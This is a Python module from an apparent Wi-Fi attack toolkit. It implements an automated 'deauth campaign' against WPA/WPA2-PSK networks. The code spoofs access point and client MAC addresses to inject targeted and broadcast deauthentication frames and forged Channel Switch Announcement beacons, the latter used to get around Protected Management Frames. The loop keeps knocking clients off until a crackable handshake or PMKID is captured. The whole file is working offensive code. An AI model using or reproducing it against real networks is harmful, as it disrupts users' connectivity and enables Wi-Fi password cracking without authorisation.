"""Deauth campaign: provoke a WPA/WPA2-PSK re-handshake for the always-on capture.

Round-robins each associated client with a two-way deauth burst, then a broadcast
deauth, then a CSA beacon burst each round, until the passive capture records a NEW
crackable handshake (or the user stops). ``AutoDeauthSettings`` turns each of the three on
or off and sets the wait after each. PMF-required targets ignore deauths: CSA only.
It needs no fake MAC and no association: a channel-only lease for TX, and the sink for
the stop condition. The always-on
capture fills ``ap.handshakes``; deauth only kicks clients into re-handshaking.
"""
from __future__ import annotations

import asyncio
import logging
import math
from dataclasses import dataclass
from typing import Callable, Optional

from rich.markup import escape

from wifit3.campaigns.eviltwin.campaign import csa_target_channel
from wifit3.crack.handshake import PSK_CAPTURE_AKMS, crackable_captures
from wifit3.dot11.csa import build_csa_beacon
from wifit3.dot11.deauth import build_deauth, deauth_nav_bytes
from wifit3.dot11.mac import BROADCAST_MAC, str_to_mac
from wifit3.dot11.pmf import PmfPosture
from wifit3.models import AccessPoint
from wifit3.persist.config import AutoDeauthSettings
from wifit3.wlan.array import WlanArray
from wifit3.wlan.interface import WlanInterface

from . import treelog
from .campaign import Campaign

logger = logging.getLogger(__name__)

BURST_ROUNDS = 10        # deauth_client rounds per client per burst
BCAST_COUNT = 20         # broadcast-deauth frames at the end of each round
CSA_COUNT = 16           # CSA beacons per burst
CSA_GAP_SEC = 0.104      # ~one beacon interval (100 TU) between CSA beacons


@dataclass
class DeauthResult:
    """Per-direction TX-ACK tally for a client-directed de-auth (see ``deauth_client``)."""
    client_acks: int = 0
    client_sent: int = 0
    ap_acks: int = 0
    ap_sent: int = 0
    measured: bool = False

    @property
    def total_acked(self) -> int:
        return self.client_acks + self.ap_acks

    @property
    def total_sent(self) -> int:
        return self.client_sent + self.ap_sent


async def deauth_broadcast(iface: WlanInterface, ap_bssid: str, count: int = 20) -> int:
    """Spray AP→broadcast de-auth frames. The caller has this card tuned to the AP's channel."""
    ap_bssid = ap_bssid.lower()
    ap_mac = str_to_mac(ap_bssid)
    frame = build_deauth(BROADCAST_MAC, ap_mac, ap_mac, 7, duration=deauth_nav_bytes("ff:ff:ff:ff:ff:ff"))
    logger.info("Injecting broadcast de-auth (%dx) on CH %d from %s",
                count, iface.current_channel, ap_bssid)
    for _ in range(count):
        await iface.send_no_wait(frame)
        await asyncio.sleep(0.01)
    return count


async def deauth_client(iface: WlanInterface, ap_bssid: str, client_bssid: str,
                        rounds: int = 10) -> DeauthResult:
    """De-auth one client both ways, tallying how many frames each endpoint ACKed.

    AP->Client frames are ACKed by the CLIENT (the ACK's RA is the AP MAC we spoofed as
    sender); Client->AP frames are ACKed by the AP (RA = the client MAC we spoofed)."""
    ap_bssid = ap_bssid.lower()
    client_bssid = client_bssid.lower()
    ap_mac = str_to_mac(ap_bssid)
    cl_mac = str_to_mac(client_bssid)
    client_deauth = build_deauth(cl_mac, ap_mac, ap_mac, 7, duration=deauth_nav_bytes(client_bssid))
    ap_deauth = build_deauth(ap_mac, cl_mac, ap_mac, 7, duration=deauth_nav_bytes(ap_bssid))
    logger.info("Injecting client de-auth (%dx pairs) on CH %d: %s <-> %s",
                rounds, iface.current_channel, ap_bssid, client_bssid)

    res = DeauthResult(measured=True)
    await iface.enable_rx_acks()
    try:
        for _ in range(rounds):
            landed_c = await iface.send_until_ack(client_deauth)
            res.client_sent += 1
            if landed_c:
                res.client_acks += 1
            landed_a = await iface.send_until_ack(ap_deauth)
            res.ap_sent += 1
            if landed_a:
                res.ap_acks += 1
            await asyncio.sleep(0.01)
    finally:
        await iface.disable_rx_acks()
    return res


class DeauthClientOnce:
    """One ``deauth_client`` burst on a device leased for the AP's channel; logs the ACK tally."""

    def __init__(self, array: WlanArray, ap: AccessPoint, client_mac: str,
                 log: Callable[[str], None]) -> None:
        self.array = array
        self.ap = ap
        self.client_mac = client_mac
        self.log = log

    async def run(self) -> None:
        self.log(f"[bold]Deauthing[/bold] client [bold]{escape(self.client_mac)}[/bold]")
        try:
            async with self.array.lease(channel=self.ap.channel, active_monitor=False) as iface:
                res = await deauth_client(iface, self.ap.bssid, self.client_mac, rounds=BURST_ROUNDS)
        except Exception as exc:
            logger.exception("Deauth %s crashed", self.client_mac)
            self.log(treelog.leaf(treelog.on_red("Deauth failed") + f" [dim]({escape(str(exc))})[/dim]"))
            return
        self.log(treelog.branch(
            f"sent {res.total_sent} deauths "
            f"[dim](AP↔Client ×{res.client_sent})[/dim]"))
        if not res.measured:  # card lacks TX-ACK detection, nothing to confirm
            self.log(treelog.leaf("[dim]ACKs unknown (device has no TX-ACK)[/dim]"))
            return
        detail = f"[dim](client {res.client_acks}/{res.client_sent} · AP {res.ap_acks}/{res.ap_sent})[/dim]"
        if res.total_acked:
            self.log(treelog.leaf(
                f"[bold][cyan]{res.total_acked}[/cyan]/{res.total_sent} ACKs[/bold] {detail}"))
        else:
            self.log(treelog.leaf(
                f"[bold][red]0[/red]/{res.total_sent} ACKs[/bold] [dim](unacknowledged)[/dim]"))


class DeauthBroadcastOnce:
    """One ``deauth_broadcast`` burst on a device leased for the AP's channel."""

    def __init__(self, array: WlanArray, ap: AccessPoint, log: Callable[[str], None]) -> None:
        self.array = array
        self.ap = ap
        self.log = log

    async def run(self) -> None:
        self.log("[bold]Deauthing[/bold] all clients [dim](AP→broadcast)[/dim]")
        try:
            async with self.array.lease(channel=self.ap.channel, active_monitor=False) as iface:
                sent = await deauth_broadcast(iface, self.ap.bssid, count=BCAST_COUNT)
        except Exception as exc:
            logger.exception("Broadcast deauth crashed")
            self.log(treelog.leaf(treelog.on_red("Deauth all failed") + f" [dim]({escape(str(exc))})[/dim]"))
            return
        # Broadcast frames are never ACKed: a neutral leaf (no green ✓).
        self.log(treelog.leaf(f"sent {sent} deauths"))


class DeauthCampaign(Campaign):
    """Deauth / CSA a WPA/WPA2-PSK target's clients until the capture records a new handshake."""

    button_id = "btn-deauth"
    key = "deauth"
    idle_label = "AutoDeauth"
    run_label = "Stop Deauth"
    idle_variant = "primary"
    run_variant = "error"

    @classmethod
    def visible(cls, ap: AccessPoint) -> bool:
        """WPA/WPA2-PSK only: a PSK-family AKM must be confirmed. Hides WEP/open/SAE-only/unconfirmed."""
        return bool(PSK_CAPTURE_AKMS & set(ap.akm_suites))

    @classmethod
    def ineligible_reason(cls, ap: AccessPoint) -> Optional[str]:
        if (ap.pmf_posture in (PmfPosture.REQUIRED, PmfPosture.INVALID)
                and not ap.last_beacon_frame):
            return "PMF required or invalid: CSA needs a captured beacon"
        return None

    def status_under_card(self) -> str:
        return "● Deauth"

    def status_headlines(self, vault) -> list[str]:
        return ["[bold cyan]● Deauth[/bold cyan] forcing a re-handshake",
                f"[dim]client acks:{self.client_acks}/{self.client_sent} · "
                f"bcast:{self.bcast_sent} · csa:{self.csa_sent}[/dim]"]

    def __init__(self, array: WlanArray, ap: AccessPoint, settings: AutoDeauthSettings):
        super().__init__(array, ap)
        self.settings = settings
        self.client_acks = 0
        self.client_sent = 0
        self.bcast_sent = 0
        self.csa_sent = 0
        self.captured = False
        self._captures_before_start: set[tuple[str, bytes]] = set()

    def _crackable_captures(self) -> set[tuple[str, bytes]]:
        ap = self.array.access_points.get(self.ap.bssid.lower())
        if ap is None:
            return set()
        return crackable_captures(ap, accepted_only=True)

    def _new_capture(self) -> bool:
        """A PMKID, or a handshake whose password the AP accepted, landed since we started."""
        return bool(self._crackable_captures() - self._captures_before_start)

    def _target_clients(self) -> list[str]:
        target = self.ap.bssid.lower()
        own = self.array.forged_macs
        return [mac for mac, c in self.array.clients.items()
                if (c.bssid or "").lower() == target and mac not in own]

    def _csa_frame(self, csa_channel: int) -> Optional[bytes]:
        beacon = self.ap.last_beacon_frame
        if not beacon:
            return None
        return build_csa_beacon(beacon, csa_channel, from_channel=self.ap.channel)

    async def _send_csa_burst(self, iface, frame: bytes) -> None:
        for _ in range(CSA_COUNT):
            if self.stopped:
                return
            await iface.send_no_wait(frame)
            self.csa_sent += 1
            await asyncio.sleep(CSA_GAP_SEC)

    async def _settle(self) -> None:
        await self.array.wait_until(lambda: self._new_capture() or self.stopped, self.settings.delay_sec)

    async def _loop(self) -> None:
        self._captures_before_start = self._crackable_captures()
        deauth_allowed = self.ap.pmf_posture in (PmfPosture.DISABLED, PmfPosture.OPTIONAL)
        each_client = self.settings.each_client and deauth_allowed
        broadcast = self.settings.broadcast and deauth_allowed
        csa_channel = csa_target_channel(self.ap.channel, self.settings.csa_channel)
        csa = self._csa_frame(csa_channel) if self.settings.csa else None
        if not each_client and not broadcast and csa is None:
            self.log(treelog.branch(treelog.on_orange("PMF Required + No beacons seen")
                                    + " [dim](nothing to send)[/dim]"))
            return
        if not deauth_allowed:
            self.log(treelog.branch(
                "[italic][orange1]PMF Required:[/orange1] Deauthing with [bold]CSA[/bold] only[/italic]"))
        async with self.array.lease(channel=self.ap.channel, active_monitor=False) as iface:
            while not self.stopped and not self._new_capture():
                clients = self._target_clients() if each_client else []
                for mac in clients:
                    if self.stopped or self._new_capture():
                        break
                    self.log(treelog.branch(f"Deauthing client [bold]{mac}[/bold] [dim](AP→Client)[/dim]"))
                    res = await deauth_client(iface, self.ap.bssid, mac, rounds=BURST_ROUNDS)
                    self.client_sent += res.total_sent
                    self.client_acks += res.total_acked
                    await self._settle()
                if not clients and not broadcast and csa is None:
                    self.log(treelog.branch("No clients yet [dim](waiting for one)[/dim]"))
                    await self.array.wait_until(lambda: bool(self._target_clients()) or self.stopped, math.inf)
                if self.stopped or self._new_capture():
                    break
                if broadcast:
                    self.log(treelog.branch("Deauthing [bold]all clients[/bold] [dim](AP→broadcast)[/dim]"))
                    self.bcast_sent += await deauth_broadcast(iface, self.ap.bssid,
                                                              count=BCAST_COUNT)
                    await self._settle()
                if self.stopped or self._new_capture() or csa is None:
                    continue
                self.log(treelog.branch(
                    f"Spoofing [bold]CSA beacons[/bold] [dim](Channel Switch Announcement to ch {csa_channel})[/dim]"))
                await self._send_csa_burst(iface, csa)
                await self._settle()
        self.captured = self._new_capture()
